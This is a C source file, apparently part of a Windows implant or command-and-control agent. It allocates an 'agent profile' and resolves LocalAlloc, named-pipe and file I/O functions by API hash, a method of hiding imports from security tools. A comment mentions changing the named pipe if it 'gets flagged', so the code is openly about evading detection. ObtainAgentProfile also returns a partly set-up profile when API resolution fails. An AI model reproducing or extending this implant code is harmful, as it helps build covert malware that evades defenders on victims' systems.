// Author: Diego Garcia Iglesias (dgarcia - TNT) 
#include "../FunctionResolver/function_resolver.h"
#include "../constants.h"
#include "../windows_definitions.h"
#include "profile.h"

void FreeAgentProfile(PAGENT_PROFILE pAgentProfile)
{
	// Only perform the operations if the pAgentProfile is a valid pointer
	if (!pAgentProfile)
		return;

	if (!pAgentProfile->LocalFree)
		return;

	pAgentProfile->LocalFree(pAgentProfile);
}

BOOL ResolveImplantAPIs(PAGENT_PROFILE pAgentProfile)
{
	pAgentProfile->LocalFree           = GetProcAddressWithHash(LocalFree_Hash);
	pAgentProfile->CreateNamedPipeA    = GetProcAddressWithHash(CreateNamedPipeA_Hash);
	pAgentProfile->ConnectNamedPipe    = GetProcAddressWithHash(ConnectNamedPipe_Hash);
	pAgentProfile->DisconnectNamedPipe = GetProcAddressWithHash(DisconnectNamedPipe_Hash);
	pAgentProfile->ReadFile            = GetProcAddressWithHash(ReadFile_Hash);
	pAgentProfile->WriteFile           = GetProcAddressWithHash(WriteFile_Hash);
	pAgentProfile->CloseHandle         = GetProcAddressWithHash(CloseHandle_Hash);

	if (
		!pAgentProfile->LocalFree ||
		!pAgentProfile->CreateNamedPipeA ||
		!pAgentProfile->ConnectNamedPipe ||
		!pAgentProfile->DisconnectNamedPipe ||
		!pAgentProfile->ReadFile ||
		!pAgentProfile->WriteFile ||
		!pAgentProfile->CloseHandle
	)
		return 0;
	
	return 1;
}


PAGENT_PROFILE ObtainAgentProfile()
{
	// MODIFY THIS IF THE NAMED PIPE GET'S FLAGGED OR TO CHANGE ENCRYPTION
	PAGENT_PROFILE       pAgentProfile      = NULL;
	P_LocalAlloc         pLocalAlloc        = NULL;

	pLocalAlloc = GetProcAddressWithHash(LocalAlloc_Hash);
	if (!pLocalAlloc)
		goto cleanup;

	// Allocate a buffer that can hold all the agent profile data
	pAgentProfile = pLocalAlloc(0, sizeof(AGENT_PROFILE));
	if (!pAgentProfile)
		goto cleanup;

	// Setup the implant profile
	pAgentProfile->LocalAlloc = pLocalAlloc;
	if (!ResolveImplantAPIs(pAgentProfile))
		goto cleanup;

cleanup:
	return pAgentProfile;
}